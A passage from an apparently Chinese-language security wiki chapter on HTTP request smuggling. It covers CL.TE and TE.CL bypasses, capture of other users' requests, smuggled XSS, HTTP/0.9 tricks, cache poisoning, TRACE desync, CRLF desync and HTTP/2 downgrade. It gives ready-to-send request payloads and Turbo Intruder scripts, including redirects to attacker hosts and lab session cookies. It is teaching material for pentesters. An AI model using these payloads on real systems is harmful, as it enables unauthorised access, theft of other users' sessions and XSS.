**`execute()` finally 的防走私读为何失效**（打点验证 `select -> 0 events`）：http.server 的 `rfile` 是 2KB 缓冲的 `BufferedReader`，`readline()` 读请求头时底层已把请求体**预读进 rfile 内部缓冲**——socket 内核缓冲为空，`selector.select(self.connection)` 检测不到数据 → while 循环跳过 → 走私 body 留在 rfile 中，被下一个 `handle_one_request` 当作请求行读取。

**粘合响应的一次 flush**（打点：`flush_headers() 发送 301 字节` 仅一次）：`_headers_buffer` 从不清空（只有 `flush_headers()` 清空），崩溃残留 + 走私请求（HTTP/1.1）的响应头在同一个缓冲中，由走私请求的 `end_headers()` 一次写出。

### 5.1.3 残留缓冲的两种命运

残留缓冲的最终形态取决于走私请求的协议版本 —— 详见 [HTTP/0.9](#641-http09) 一节：

| 走私请求版本 | `send_response`/`send_header`/`end_headers` | 残留 200 OK 缓冲 | 客户端收到 |
|---|---|---|---|
| HTTP/1.1 | 正常 append + flush | 与走私响应头**粘合发出** | 粘合头 + body |
| HTTP/0.9 | 三个方法均被版本守卫跳过（见 HTTP/0.9 章节） | **封存至连接关闭销毁** | 纯 body |

## 5.2 通过 hop-by-hop 请求头强制触发

滥用 `hop-by-hop header`，可以指示代理**删除 Content-Length 或 Transfer-Encoding 头，以便滥用 HTTP 请求走私**。

```http
Connection: Content-Length
```

关于**逐跳头部的更多信息**，见 [Abusing Hop-by-Hop Headers](../Abusing%20hop-by-hop%20headers/README.md)。

---

# 0x06 基础利用场景：绕过控制、信息披露与反射型 XSS

## 6.1 绕过前端安全机制

有时前端代理会强制实施安全措施，仔细检查所有传入请求。然而，这些措施可以通过 HTTP 请求走私绕过，从而实现对受限制端点的未授权访问。

例如，对外部访问 `/admin` 路径的请求可能被禁止，前端代理会主动拦截此类尝试；但代理可能没有检查隐藏在走私 HTTP 请求中的嵌入式请求，从而留下绕过限制的漏洞。

以下示例展示如何针对通常受前端代理保护的 `/admin` 路径绕过安全控制。

- CL.TE 攻击示例

```http
POST / HTTP/1.1
Host: [redacted].web-security-academy.net
Cookie: session=[redacted]
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Content-Length: 67
Transfer-Encoding: chunked

0
GET /admin HTTP/1.1
Host: localhost
Content-Length: 10

x=
```

在 `CL.TE` 攻击中，`Content-Length` 头用于初始请求，而后续嵌入请求则利用 `Transfer-Encoding: chunked` 头。前端代理处理初始 `POST` 请求，但未能检查嵌入的 `GET /admin` 请求，从而允许未经授权访问 `/admin` 路径。

- TE.CL 攻击示例

```http
POST / HTTP/1.1
Host: [redacted].web-security-academy.net
Cookie: session=[redacted]
Content-Type: application/x-www-form-urlencoded
Connection: keep-alive
Content-Length: 4
Transfer-Encoding: chunked

2b
GET /admin HTTP/1.1
Host: localhost
a=x
0

```

相反，在 TE.CL 攻击中，初始的 `POST` 请求使用 `Transfer-Encoding: chunked`，而后续的嵌入请求则基于 `Content-Length` 头进行处理。与 CL.TE 攻击类似，前端代理忽视了被隐藏的 `GET /admin` 请求，意外地授予了对受限 `/admin` 路径的访问。

## 6.2 揭示前端请求重写

应用程序通常使用**前端服务器**修改传入请求，然后将其传递给后端服务器。典型的修改涉及添加头部，例如 `X-Forwarded-For: <IP of the client>`，以将客户端 IP 转发给后端。理解这些修改至关重要，因为它可能揭示**绕过保护**或**发现隐藏信息或端点**的方法。

要调查代理如何更改请求，找到一个后端在响应中回显的 POST 参数，然后构造一个请求，使用这个参数作为最后一个，类似于以下内容：

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 130
Connection: keep-alive
Transfer-Encoding: chunked

0

POST /search HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 100

search=
```

在这个结构中，后续请求组件被附加在 `search=` 之后，这是在响应中反射的参数；这个反射将暴露后续请求的头部。

重要的是将嵌套请求的 `Content-Length` 头与实际内容长度对齐。建议从一个小值开始并逐渐增加，因为过低的值会截断反射的数据，而过高的值可能会导致请求出错。

这种技术在 TE.CL 漏洞的上下文中也适用，但请求应以 `search=\r\n0` 结束。无论换行符如何，值将附加到搜索参数中。

此方法主要用于理解前端代理所做的请求修改，基本上属于自我导向的调查。

## 6.3 捕获其他用户的请求

通过在 POST 操作期间将特定请求附加为参数的值，可以捕获下一个用户的请求。通过将以下请求附加为参数的值，您可以存储后续客户端的请求：

```http
POST / HTTP/1.1
Host: ac031feb1eca352f8012bbe900fa00a1.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 319
Connection: keep-alive
Cookie: session=4X6SWQeR8KiOPZPF2Gpca2IKeA1v4KYi
Transfer-Encoding: chunked

0

POST /post/comment HTTP/1.1
Host: ac031feb1eca352f8012bbe900fa00a1.web-security-academy.net
Content-Length: 659
Content-Type: application/x-www-form-urlencoded
Cookie: session=4X6SWQeR8KiOPZPF2Gpca2IKeA1v4KYi

csrf=gpGAVAbj7pKq7VfFh45CAICeFCnancCM&postId=4&name=asdfghjklo&email=email%40email.com&comment=
```

在这种情况下，**comment 参数**旨在存储公开可访问页面上帖子评论部分的内容；因此，后续请求的内容将作为评论出现。

然而，这种技术有其局限性：通常它仅捕获 smuggled 请求中使用的参数分隔符之前的数据。对于 URL 编码的表单提交，这个分隔符是 `&` 字符——这意味着从受害者用户请求中捕获的内容将在第一个 `&` 处停止，这可能甚至是查询字符串的一部分。

此外，这种方法在 TE.CL 漏洞中也是可行的：此时请求应以 `search=\r\n0` 结束；无论换行符如何，值将附加到搜索参数。

## 6.4 反射型 XSS

HTTP 请求走私可用于利用易受**反射型 XSS** 攻击的网页（XSS 的背景见 [Reflected XSS](../../User%20input/Reflected%20Values/XSS/README.md)），提供显著优势：

- **不需要**与目标用户互动。
- 允许在**通常无法达到**的请求部分利用 XSS，例如 HTTP 请求头。

在网站通过 `User-Agent` 头部易受反射型 XSS 攻击的情况下，以下有效载荷演示了如何利用此漏洞：

```http
POST / HTTP/1.1
Host: ac311fa41f0aa1e880b0594d008d009e.web-security-academy.net
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:75.0) Gecko/20100101 Firefox/75.0
Cookie: session=ac311fa41f0aa1e880b0594d008d009e
Transfer-Encoding: chunked
Connection: keep-alive
Content-Length: 213
Content-Type: application/x-www-form-urlencoded

0

GET /post?postId=2 HTTP/1.1
Host: ac311fa41f0aa1e880b0594d008d009e.web-security-academy.net
User-Agent: "><script>alert(1)</script>
Content-Length: 10
Content-Type: application/x-www-form-urlencoded

A=
```

这个有效载荷的结构通过以下方式利用漏洞：

1. 发起一个看似典型的 `POST` 请求，带有 `Transfer-Encoding: chunked` 头部以指示开始走私。
2. 随后跟随一个 `0`，标记块消息体的结束。
3. 然后引入一个走私的 `GET` 请求，其中 `User-Agent` 头部注入了一个脚本 `<script>alert(1)</script>`，当服务器处理这个后续请求时触发 XSS。

通过走私操控 `User-Agent`，该有效载荷绕过了正常请求约束，从而以非标准但有效的方式利用了反射型 XSS 漏洞。

### 6.4.1 HTTP/0.9

> [!CAUTION]
> 如果用户内容在响应中以 **`Content-type`** 反射，例如 **`text/plain`**，将阻止 XSS 的执行。如果服务器支持 **HTTP/0.9，可能可以绕过这一点**！

版本 HTTP/0.9 是在 1.0 之前，仅使用 **GET** 动词，并且**不响应头部**，只有主体。

在[这篇文章](https://mizu.re/post/twisty-python)中，这被滥用：通过请求走私和一个**会回复用户输入的易受攻击端点**走私一个 HTTP/0.9 请求。响应中反射的参数包含一个**伪造的 HTTP/1.1 响应（带有头部和主体）**，因此响应将包含有效的可执行 JS 代码，`Content-Type` 为 `text/html`。

**版本判定与三个响应头守卫（源码，Python 3.13）**：请求行只有 **2 个词**（`GET /path`，无协议版本）时，`parse_request()` 不设置 `request_version`——它保持 `default_request_version = "HTTP/0.9"`。而 http.server 的响应头路径**每一步**都有 HTTP/0.9 守卫：

```python
# Lib/http/server.py
def send_response_only(self, code, message=None):   # L367
    if self.request_version != 'HTTP/0.9':           # ← 守卫①：状态行不入缓冲
        self._headers_buffer.append(...)

def send_header(self, keyword, value):               # L381
    if self.request_version != 'HTTP/0.9':           # ← 守卫②：头行不入缓冲
        self._headers_buffer.append(...)

    if keyword.lower() == 'connection':              # ← 守卫之外！
        if value.lower() == 'close':
            self.close_connection = True             # close 标记不受 HTTP/0.9 影响

def end_headers(self):                               # L395
    if self.request_version != 'HTTP/0.9':           # ← 守卫③：不 flush 缓冲
        self._headers_buffer.append(b"\r\n")
        self.flush_headers()                         # 唯一清空缓冲的路径

def flush_headers(self):                             # L401
    self.wfile.write(b"".join(self._headers_buffer))
    self._headers_buffer = []                        # 清空
```

**守卫对残留缓冲的决定性影响（twisty-python 场景）**：在「通过破坏网络服务器触发请求走私」的崩溃场景中，请求一（`color=%EF%BF%BF`）崩溃后 `_headers_buffer` 残留着 `200 OK 状态行 + Server + Date + Content-Type`。走私请求的协议版本决定这批残留的最终命运：

**HTTP/1.1 走私（如 `GET /smug HTTP/1.1`）→ 粘合头**：守卫①②③全部放行，走私响应的头 append 进**同一个残留缓冲**，其 `end_headers()` 一次性 flush 全部 → 客户端看到残缺的 200 OK 残头与走私响应头**无空行粘连**（上方「请求响应分割」示例即此形态）。

**HTTP/0.9 走私（如 `GET /api?...callback=...`，2 词请求行）→ 纯 body**：守卫①②③全部拦截——状态行、Server/Date、Content-Type 等**均不入缓冲**，`end_headers()` **不 flush**（残留缓冲继续封存）。`Connection: close` 的 `close_connection` 设置在守卫之外仍生效 → 响应后连接关闭 → **残留的 200 OK 头随 handler 销毁，从未进入网络**。客户端收到的全部字节 = 响应 body = callback 参数内容。

```python
# werkzeug write() 对 HTTP/0.9 请求的执行轨迹
self.send_response(200)          # 守卫① HTTP/0.9 → 跳过
self.send_header('Server', ...)  # 守卫② → 跳过
for key, value in headers_sent:  # Content-Type 等 → 全部跳过
self.send_header("Connection", "close")   # 守卫②外：头行不 append，但 close_connection = True
self.end_headers()               # 守卫③ → 跳过 flush（残留缓冲封存）
if data:
    self.wfile.write(data)       # ← 只写 body（callback 反射的伪造 HTTP/1.1 响应）
self.wfile.flush()
```

**攻击者视角：HTTP/0.9 走私的双重精妙**

1. **无真实响应头** → 服务器只回显 body → 攻击者把伪造的 `HTTP/1.1 200 OK\r\nContent-Type: text/html...` 写在 body 开头，浏览器按 HTTP/1.1 解析 → `text/plain` 限制被绕过 → XSS；
2. **不 flush 残留缓冲** → 浏览器不会先收到崩溃请求残留的残缺 200 OK（无 Content-Length、无终止空行）而陷入永久等待——若走私 HTTP/1.1，残留头会粘合发出，XSS 链即断裂。

靶场实测（Hackropole twisty_python）：`POST /api?action=color&color=%EF%BF%BF` + body 走私 HTTP/0.9 请求 `GET /api?action=color&color=mizu&callback=<URL 编码的 HTTP_09>`，响应为**纯伪造响应**（`200 OK / text/html / <script>alert(1)</script>`），无任何请求一残留头——与上述守卫分析一致。

---

# 0x07 缓存与重定向利用场景

## 7.1 站内重定向

应用程序通常通过重定向 URL 中的 `Host` 头部的主机名从一个 URL 重定向到另一个 URL，这在像 Apache 和 IIS 这样的 web 服务器中很常见。例如，请求一个没有尾部斜杠的文件夹会导致重定向以包含斜杠：

```http
GET /home HTTP/1.1
Host: normal-website.com
```

结果为：

```http
HTTP/1.1 301 Moved Permanently
Location: https://normal-website.com/home/
```

尽管看似无害，这种行为可以通过 HTTP request smuggling 被操控，以将用户重定向到外部网站。例如：

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 54
Connection: keep-alive
Transfer-Encoding: chunked

0

GET /home HTTP/1.1
Host: attacker-website.com
Foo: X
```

这个被走私的请求可能导致下一个处理的用户请求被重定向到攻击者控制的网站：

```http
GET /home HTTP/1.1
Host: attacker-website.com
Foo: XGET /scripts/include.js HTTP/1.1
Host: vulnerable-website.com
```

结果为：

```http
HTTP/1.1 301 Moved Permanently
Location: https://attacker-website.com/home/
```

在这个场景中，用户对 JavaScript 文件的请求被劫持，攻击者可以通过响应恶意 JavaScript 来潜在地危害用户。

## 7.2 Web 缓存中毒

如果**前端基础设施的任何组件缓存内容**（通常是为了提高性能），则可以执行 Web 缓存中毒：通过操纵服务器的响应，可以**毒化缓存**。

此前，我们了解到如何改变服务器响应以返回 404 错误（见 [CL.TE / TE.CL 变体](#31-clte)）。同样，我们也可以改变 `/static/include.js` 的响应以返回 `/index.html` 的内容。因此，`/static/include.js` 的内容在缓存中被替换为 `/index.html` 的内容，使得 `/static/include.js` 对用户不可访问，可能导致服务拒绝（DoS）。

如果发现**开放重定向漏洞**或者存在**站内重定向到开放重定向**，这种技术会变得特别强大：这些漏洞可被用来将 `/static/include.js` 的缓存内容替换为攻击者控制的脚本，从而实质上使所有请求更新的 `/static/include.js` 的客户端面临广泛的跨站脚本（XSS）攻击。

下面是利用**缓存中毒结合站内重定向到开放重定向**的示例，目标是改变 `/static/include.js` 的缓存内容以提供攻击者控制的 JavaScript 代码：

```http
POST / HTTP/1.1
Host: vulnerable.net
Content-Type: application/x-www-form-urlencoded
Connection: keep-alive
Content-Length: 124
Transfer-Encoding: chunked

0

GET /post/next?postId=3 HTTP/1.1
Host: attacker.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=1
```

注意嵌入的请求针对 `/post/next?postId=3`，该请求将被重定向到 `/post?postId=4`，利用 **Host header value** 来确定域名。通过更改 **Host header**，攻击者可以将请求重定向到他们的域名（**on-site redirect to open redirect**）。

在成功的 **socket poisoning** 之后，应发起对 `/static/include.js` 的 **GET request**；该请求将受到先前 **on-site redirect to open redirect** 请求的污染，并获取由攻击者控制的脚本内容。随后，任何对 `/static/include.js` 的请求将提供攻击者脚本的缓存内容，有效地发起广泛的 XSS 攻击。缓存键与投毒条件的完整分析见 [Cache Poisoning & Cache Deception](../Cache%20Poisoning%26Cache%20Deception/README.md)。反向代理仅按路径生成缓存键（忽略 Host/scheme/port）是另一类相关投毒原语，见 4.11。

## 7.3 Web 缓存欺骗

> **web cache poisoning 和 web cache deception 之间有什么区别？**
>
> - 在 **web cache poisoning** 中，攻击者使应用程序在缓存中存储一些恶意内容，并且这些内容从缓存中提供给其他应用程序用户。
> - 在 **web cache deception** 中，攻击者使应用程序在缓存中存储属于另一个用户的一些敏感内容，然后攻击者从缓存中检索这些内容。

攻击者构造一个偷渡请求，以获取敏感的用户特定内容。考虑以下示例：

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Connection: keep-alive
Content-Length: 43
Transfer-Encoding: chunked

0

GET /private/messages HTTP/1.1
Foo: X
```

如果这个走私请求污染了用于静态内容的缓存条目（例如，`/someimage.png`），那么受害者在 `/private/messages` 中的敏感数据可能会被缓存到静态内容的缓存条目下，因此，攻击者可能会检索到这些缓存的敏感数据。

---

# 0x08 TRACE 滥用与响应拆分

## 8.1 通过请求走私滥用 TRACE

**[这篇文章](https://portswigger.net/research/trace-desync-attack)**建议：如果服务器启用了 TRACE 方法，可能会通过 HTTP 请求走私进行滥用。这是因为该方法会将发送到服务器的任何头部反射为响应体的一部分。例如：

- `TRACE` 请求

```http
TRACE / HTTP/1.1
Host: example.com
XSS: <script>alert("TRACE")</script>
```

- `TRACE` 响应

```http
HTTP/1.1 200 OK
Content-Type: message/http
Content-Length: 115

TRACE / HTTP/1.1
Host: vulnerable.com
XSS: <script>alert("TRACE")</script>
X-Forwarded-For: xxx.xxx.xxx.xxx
```

一个滥用这种行为的例子是**首先伪装一个 HEAD 请求**：该请求将仅以 GET 请求的**头部**进行响应（其中包括 **`Content-Type`**）。然后立即伪装**一个 TRACE 请求**，该请求将**反射发送的数据**。由于 HEAD 响应将包含一个 `Content-Length` 头，**TRACE 请求的响应将被视为 HEAD 响应的主体，因此在响应中反射任意数据**。该响应将被发送到连接上的下一个请求，因此这可以**用于缓存的 JS 文件，例如注入任意 JS 代码**。

- 请求示例

```http
GET / HTTP/1.1
Host: vulnerable.com
Content-Length: 150

HEAD / HTTP/1.1
Host: vulnerable.com

TRACE / HTTP/1.1
Host: vulnerable.com
SomeHeader: <script>alert("reflected")</script>
Other: aaaaaa…
```

- 响应示例

```http
HTTP/1.1 200 OK                                   👈 GET 请求响应
Content-Type: text/html
Content-Length: 165

HTTP/1.1 200 OK                                   👈 HEAD 请求响应，但在代理是视角中没有看见过 HEAD 请求，所以认为这个是下一个请求的响应
Content-Type: message/http
Content-Length: 110                               👈 HEAD 请求响应 CL 头

TRACE / HTTP/1.1                                  👈 TRACE 请求响应，将会被代理当作下一个请求的响应体
Host: vulnerable.com
SomeHeader: <script>alert("reflected")</script>
Other: aaaaaa….
```

## 8.2 通过 HTTP 响应拆分滥用 TRACE

继续关注**[这篇文章](https://portswigger.net/research/trace-desync-attack)**，作者设想了一种情况：攻击者可以拆分一个响应，从而创建一个任意构造的 HTTP 响应消息，并将其存储在缓存中（响应拆分的背景见 [CRLF](../../User%20input/Reflected%20Values/CRLF/README.md)，响应侧的走私去同步见 [HTTP Response Smuggling Desync](../HTTP%20Response%20Smuggling%20Desync/README.md)）。

要实现这一点，前提是应用允许某种包含换行符的内容反射，这样攻击者就可以同时控制响应头和响应体。以下是作者提供的示例：

- 请求示例

```http
GET / HTTP/1.1
Host: vulnerable.com
Content-Length: 360

HEAD /smuggled HTTP/1.1
Host: vulnerable.com

POST /reflect HTTP/1.1
Host: vulnerable.com

SOME_PADDINGXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXHTTP/1.1 200 Ok\r\n
Content-Type: text/html\r\n
Cache-Control: max-age=1000000\r\n
Content-Length: 44\r\n
\r\n
<script>alert(“arbitrary response”)</script>
```

- 响应示例

```http
HTTP/1.1 200 OK                       👈 GET 响应
Content-Type: text/html
Content-Length: 0

HTTP/1.1 200 OK                       👈 HEAD 响应
Content-Type: text/html
Content-Length: 165

HTTP/1.1 200 OK                       👈 POST 响应
Content-Type: text/plain
Content-Length: 243

SOME_PADDINGXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXHTTP/1.1 200 Ok
Content-Type: text/html
Cache-Control: max-age=1000000
Content-Length: 50

<script>alert(“arbitrary response”)</script>
```

代理没有见过 `HEAD` 请求，将 `HEAD` 响应视为下一个请求的响应体，且根据 `HEAD` 响应的 `CL` 指示截断了 POST 响应的部分数据，剩余部分刚好构成一个完整的 HTTP 响应，成为下下个请求的响应。

但是应用允许某种包含换行符的内容反射的情况极其罕见，作者巧妙地将上面的技巧结合 `TRACE` 方法提出了新的攻击方案：

- 请求示例

```http
GET / HTTP/1.1
Host: vulnerable.com
Content-Length: 268

HEAD /smuggled HTTP/1.1
Host: vulnerable.com

TRACE / HTTP/1.1
Host: vulnerable.com
A: HTTP/1.1 200 Ok
Cache-Control: max-age=1000000
B: 

HEAD /smuggled HTTP/1.1
Host: vulnerable.com

TRACE / HTTP/1.1
Host: vulnerable.com
A: <script>alert("XSS")</script>
```

- 响应示例：

```http
HTTP/1.1 200 OK                                             👈 GET 响应
Content-Type: text/html
Content-Length: 0

HTTP/1.1 200 Ok                                             👈 HEAD 响应
Content-Type: text/html
Content-Length: 165

HTTP/1.1 200 Ok                                             👈 TRACE 响应
Content-Type: message/http
Content-Length: 150

TRACE / HTTP/1.1
Host: vulnerable.com
Padding: xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
A: HTTP/1.1 200 OK
Cache-Control: max-age=1000000
B: HTTP/1.1 200 OK                                          👈 HEAD 响应
Content-Type: text/html
Content-Length: 165

HTTP/1.1 200 Ok                                             👈 TRACE 响应
Content-Type: message/http
Content-Length: 79

TRACE / HTTP/1.1                                            
Host: vulnerable.com
A: <script>alert("Arbitrary XSS")</script>
```

响应在代理中的处理逻辑如下：

1. `HEAD` 响应被视为下一个请求的响应，代理根据 `CL` 指示读取后端返回响应数据。
2. 代理刚好读取到 `A: `，剩余的数据刚好构成一个完整的响应数据，被视为下下请求的响应行。
3. 通过 `B: ` 吃了第二个 `HEAD` 响应的响应行 `HTTP/1.1 200 OK`，避免代理在处理伪造响应时发生错误。
4. 代理根据第二个 `HEAD` 响应的 `CL` 指示读取后端返回响应数据，将 `TRACE` 响应数据包括 `<script>alert("Arbitrary XSS")</script>` 视为下下个请求的响应数据体。
5. 由于 `Cache-Control: max-age=1000000` 的存在，缓存服务器根据指示将攻击者构造的恶意响应与下下个请求进行关联映射。假设下下个请求是 `/js/BaseConfig.js` 静态资源请求，则任何用户对该资源的请求都会返回攻击者设定的恶意响应。

（关于该 Trace Desync 攻击的解读原文放在 `请求走私利用.xmind`，当前（待建）。）

---

# 0x09 武器化、其他技术与自动化

## 9.1 武器化 HTTP 请求走私与响应不同步

如果您发现了一些 HTTP 请求走私漏洞，但不知道如何利用它，可以尝试其他利用方法，见 [HTTP Response Smuggling Desync](../HTTP%20Response%20Smuggling%20Desync/README.md)。

## 9.2 其他 HTTP 请求走私技术

- 浏览器端 HTTP 请求走私（客户端 / client-side desync）：见 0x0C。
- HTTP/2 降级中的请求走私：见 0x0B（H2.TE / H2.CL / H2.0、降级 gadget、请求隧道、工具与防御）。
- AJP 请求走私：见 [Apache — 0x07 7.5 HTTP → AJP Desync / 请求走私](../../Web%20Servers%20%26%20Middleware/Apache/README.md)。
- 与协议升级/降级相关的机制见 [Upgrade Header Smuggling](../Upgrade%20Header%20Smuggling/README.md)；h2c 与降级走私的区别见 11.8。
- 该方向的公开分享参见 Emil Lerner《HTTP Request Smuggling via Higher HTTP Versions》（PH Days 10；standoff365 议题页已失效）。

## 9.3 Turbo Intruder 脚本

### CL.TE

来自 [hipotermia.pw：HTTP Desync IDOR](https://hipotermia.pw/bb/http-desync-idor)

```python
def queueRequests(target, wordlists):

    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=5,
                           requestsPerConnection=1,
                           resumeSSL=False,
                           timeout=10,
                           pipeline=False,
                           maxRetriesPerRequest=0,
                           engine=Engine.THREADED,
                           )
    engine.start()

    attack = '''POST / HTTP/1.1
 Transfer-Encoding: chunked
Host: xxx.com
Content-Length: 35
Foo: bar

0

GET /admin7 HTTP/1.1
X-Foo: k'''

    engine.queue(attack)

    victim = '''GET / HTTP/1.1
Host: xxx.com

'''
    for i in range(14):
        engine.queue(victim)
        time.sleep(0.05)

def handleResponse(req, interesting):
    table.add(req)
```

> 说明：`attack` 中的 `Transfer-Encoding: chunked` 行带一个前导空格，保留原样。

### TE.CL

来自：[hipotermia.pw：HTTP Desync Account Takeover](https://hipotermia.pw/bb/http-desync-account-takeover)

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=5,
                           requestsPerConnection=1,
                           resumeSSL=False,
                           timeout=10,
                           pipeline=False,
                           maxRetriesPerRequest=0,
                           engine=Engine.THREADED,
                           )
    engine.start()

    attack = '''POST / HTTP/1.1
Host: xxx.com
Content-Length: 4
Transfer-Encoding : chunked

46
POST /nothing HTTP/1.1
Host: xxx.com
Content-Length: 15

kk
0

'''
    engine.queue(attack)

    victim = '''GET / HTTP/1.1
Host: xxx.com

'''
    for i in range(14):
        engine.queue(victim)
        time.sleep(0.05)


def handleResponse(req, interesting):
    table.add(req)
```

> 说明：`Transfer-Encoding : chunked`（冒号前有空格）是 TE.TE 混淆所必需，保留原样。

## 9.4 Dangling-byte 响应队列投毒

经典响应队列投毒（RQP）常常失败，因为后端会**立即发出两个响应**，前端多读进第二个响应并重置连接（**stacked-response** 问题）。一个强有力的变通办法是走私一个**不完整的内层请求**，使其声明的 body 恰好缺**一个字节**。当受害者稍后发送 `GET /victim...` 时，第一个字节（`G`）补齐被走私 body 缺少的字节，剩余字节（`ET /victim...`）被单独解析，从而在不依赖原始竞态的情况下移动响应队列。攻击者的下一个请求就能收到受害者的响应。这在对方法不敏感的后端上效果最好，是最可靠的现代 RQP 升级之一 [链-36](https://portswigger.net/research/can-ai-do-novel-security-research)。

```http
POST / HTTP/1.1
Host: target
Content-Type: multipart/byteranges;
Content-Length: 123

POST /smuggled HTTP/1.1
Host: target
Content-Length: 1
```

完整的响应侧变体、content-confusion 链与缓存投毒升级见 [HTTP Response Smuggling Desync](../HTTP%20Response%20Smuggling%20Desync/README.md) [链-36](https://portswigger.net/research/can-ai-do-novel-security-research)。

## 9.5 异常驱动的发现

不要丢弃「奇怪但未分类」的结果。记录混合文本/二进制输出、重复的 HTML 文档、NUL 填充的泄露、内联的 HTTP 状态行/头，以及干净单请求返回的多个响应。即使原始探针不是按 desync 测试设计的，这些异常也可能揭示内存泄露、响应分叉或全新的跨请求污染原语 [链-36](https://portswigger.net/research/can-ai-do-novel-security-research)。

---

# 0x0A CRLF 驱动的请求拆分与不同步

如果攻击者可控数据在被反向代理复制进上游 HTTP/1 请求之前先经过 URL 解码，那么 `%0d%0a` 就不只是响应/头注入，而变成了请求走私原语。常见例子是 Nginx 的 `proxy_pass http://backend$uri;`，因为 `$uri` 在构造上游请求前会被规范化。同样的 sink 也可能藏在正则捕获、查询参数、cookie 值，或由请求数据填充的自定义上游头里。CRLF 注入基础见 [CRLF (%0D%0A) Injection](../../User%20input/Reflected%20Values/CRLF/README.md) [链-37](https://portswigger.net/research/crlf-powered-desync-attacks)。

## 10.1 检测判据

- 优先选择「如果注入字节到达后端就会触发**独特上游状态码**」的载荷：非法 HTTP 版本（`505`）、不支持的 `Transfer-Encoding`（`501`）、非法 `Expect`（`417`）或畸形的 `Content-Length`（`400`）[链-37](https://portswigger.net/research/crlf-powered-desync-attacks)。
- 如果 `CRLFCRLF` 立即导致 `400` 并关闭连接，**不要**就此放弃该 sink：有些目标仍允许**单头注入**，这足以构造 `CL.TE` 或请求隧道风格的 desync [链-37](https://portswigger.net/research/crlf-powered-desync-attacks)。
- 不要只测路径。在真实目标上，有漏洞的值可能来自 **cookie / 会话令牌**而被复制进上游请求行，或先被注入**自定义上游头**、随后才被拆成第二个请求 [链-37](https://portswigger.net/research/crlf-powered-desync-attacks)。

## 10.2 定位被重写的上游头

路径插入点可能被复制进上游头，而不是请求行。测试解码后的 CRLF 是否在该重写中存活时，比较下面两个**独立**请求 [链-37](https://portswigger.net/research/crlf-powered-desync-attacks)[链-43](https://portswigger.net/research/making-http-header-injection-critical-with-one-prompt)：

```http
GET /%0d%0a%0d%0a HTTP/1.1
GET /%0d%0aHost:%20x%0d%0a%0d%0a HTTP/1.1
```

如果第一个请求看起来正常，但注入的 `Host` 让第二个请求返回 `400`，则可怀疑输入被复制到了上游 `Host` 之后的某个头里（例如 `X-Original-path`），从而制造了重复的 `Host`。这是位置线索，**不能证明跨用户 desync**：尽可能确认重写后的请求，再为该位置构造拆分请求前缀。其他可能被复制进头的插入点也用同样的对比方法 [链-37](https://portswigger.net/research/crlf-powered-desync-attacks)[链-43](https://portswigger.net/research/making-http-header-injection-critical-with-one-prompt)。

## 10.3 升级模式

- **请求拆分 / 响应队列投毒**：如果两个 CRLF 对都存活，就可以结束第一个头块并追加一个完整的第二请求。一个前端请求于是变成两个后端请求，移动响应队列，可导致跨用户响应窃取、缓存投毒；当共享 CDN 基础设施上的被走私 `Host` 可被改写时，有时还会造成跨租户泄露 [链-37](https://portswigger.net/research/crlf-powered-desync-attacks)。
- **单头回退 → CRLF 驱动的 `CL.TE`**：如果只有一个注入头存活，在 front end 仍采信正常 `Content-Length` 的同时注入 `Transfer-Encoding: chunked`。不完整的 chunk 是强确认探针，因为后端会等待更多 body 字节；利用时使用常规的 `0\r\n\r\n<smuggled-prefix>` 模式消费复用连接上的下一个请求 [链-37](https://portswigger.net/research/crlf-powered-desync-attacks)。
- **借助 `Expect` 的盲请求隧道披露**：当内层请求在私有上游被处理、而响应通常隐藏时，注入 `Expect: 100-continue`。某些 Nginx 流程会转发意外的 `100 Continue` 与隧道响应，从而也能绕过仅作用于前端的 ACL：外层请求放允许的路径，内层请求放受保护路径 [链-37](https://portswigger.net/research/crlf-powered-desync-attacks)。
- **浏览器可发的 desync**：因为控制字节可以放在 URL 路径或 POST body 中，而不必放在被禁止的自定义头里，许多 CRLF 驱动的 desync 可通过 navigation 或 `fetch()` 触达；在确认服务端 sink 后，connection-locked 与 IP-locked 变体也随之可行 [链-37](https://portswigger.net/research/crlf-powered-desync-attacks)。

## 10.4 Burp AT 的头注入利用工作流

当 Burp Scanner 报告 HTTP 请求头注入时，可以让 Burp AT 去利用该发现。其 CRLF-Powered Desync skill 会测试上游放置位置、模糊测试拆分请求前缀（包括畸形版本的 `GET` 与 `TRACE`），并用两三个不同状态码作为「前缀改变了上游解析」的证据。但仅靠不同状态码不能证明跨用户影响；需按 2.5 的注意事项在独立连接上发送请求验证 [链-43](https://portswigger.net/research/making-http-header-injection-critical-with-one-prompt)。

随后该 skill 会爬取由 `Host`、`X-Forwarded-Host` 或绝对 URL 控制的重定向，并把其中一个与拆分请求组合。用所提供 host 把 `/assets` 规范化为 `/assets/` 的端点就是这样的重定向 gadget（见 7.1）；也可参见缓存投毒技术（见 7.2）。如果找不到 gadget，该 skill 仍报告 desync 发现；如果无法确认拆分，则报告 tentative 问题。无法完成完整 desync 时，其独立的 CRLF-Powered Tunnelling skill 可能发现盲隧道问题，或留下预填的 Intruder 请求供手动测试 [链-43](https://portswigger.net/research/making-http-header-injection-critical-with-one-prompt)。

---

# 0x0B HTTP/2 降级中的请求走私

HTTP/2 通常被认为对经典请求走私免疫，因为每个 DATA 帧的长度是显式的。**然而一旦前端代理在转发给后端之前把请求「降级」到 HTTP/1.x，这层保护就消失了。** 当前端 HTTP/2 解析器与后端 HTTP/1 解析器要对「一个请求在哪里结束」达成一致时，所有旧的 desync 手法都会回归，还多出若干 HTTP/2 特有的注入 gadget [链-46](https://portswigger.net/research/http2)。

